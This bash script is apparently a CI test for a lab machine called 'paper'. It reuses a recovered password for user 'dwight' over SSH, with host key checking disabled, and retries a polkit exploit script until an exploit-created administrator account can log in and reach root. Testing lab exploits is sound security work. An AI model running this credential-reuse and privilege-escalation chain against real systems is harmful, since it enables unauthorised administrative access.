#!/usr/bin/env bash
set -Eeuo pipefail

: "${TARGET_IP:?TARGET_IP is required}"
: "${RECOVERED_CREDENTIAL_FILE:?RECOVERED_CREDENTIAL_FILE is required}"
: "${ADMIN_PASSWORD:?ADMIN_PASSWORD is required}"
: "${RUNNER_TEMP:?RUNNER_TEMP is required}"

export TARGET_IP RECOVERED_CREDENTIAL_FILE
bash labs/paper/tests/web-smoke.sh
bash labs/paper/tests/user-e2e.sh

DWIGHT_PASSWORD=$(cat "$RECOVERED_CREDENTIAL_FILE")
test -n "$DWIGHT_PASSWORD"

PASSWORD="$DWIGHT_PASSWORD" TARGET_IP="$TARGET_IP" bash labs/paper/tests/polkit-copy.sh

sshpass -p "$DWIGHT_PASSWORD" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  "dwight@$TARGET_IP" 'for i in $(seq 1 10); do u="paperadmin$i"; if getent passwd "$u" >/dev/null; then echo "$u existed before the exploit" >&2; exit 1; fi; done'

ADMIN_USER=''
for attempt in $(seq 1 10); do
  ADMIN_USER="paperadmin$attempt"
  echo "[polkit] exploit attempt $attempt/10 using a fresh local account"
  PASSWORD="$DWIGHT_PASSWORD" ADMIN_PASSWORD="$ADMIN_PASSWORD" ADMIN_USER="$ADMIN_USER" \
    TARGET_IP="$TARGET_IP" bash labs/paper/tests/polkit-run.sh || true
  if sshpass -p "$ADMIN_PASSWORD" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
      "$ADMIN_USER@$TARGET_IP" 'test "$(id -un)" = "$(whoami)"' >/dev/null 2>&1; then
    printf '%s' "$ADMIN_USER" > "$RUNNER_TEMP/paper-admin-user"
    echo '[polkit] exploit-created administrator authenticates over SSH'
    break
  fi
done

test -s "$RUNNER_TEMP/paper-admin-user"
ADMIN_USER=$(cat "$RUNNER_TEMP/paper-admin-user")
PASSWORD="$ADMIN_PASSWORD" ADMIN_PASSWORD="$ADMIN_PASSWORD" ADMIN_USER="$ADMIN_USER" \
  TARGET_IP="$TARGET_IP" bash labs/paper/tests/polkit-root-check.sh
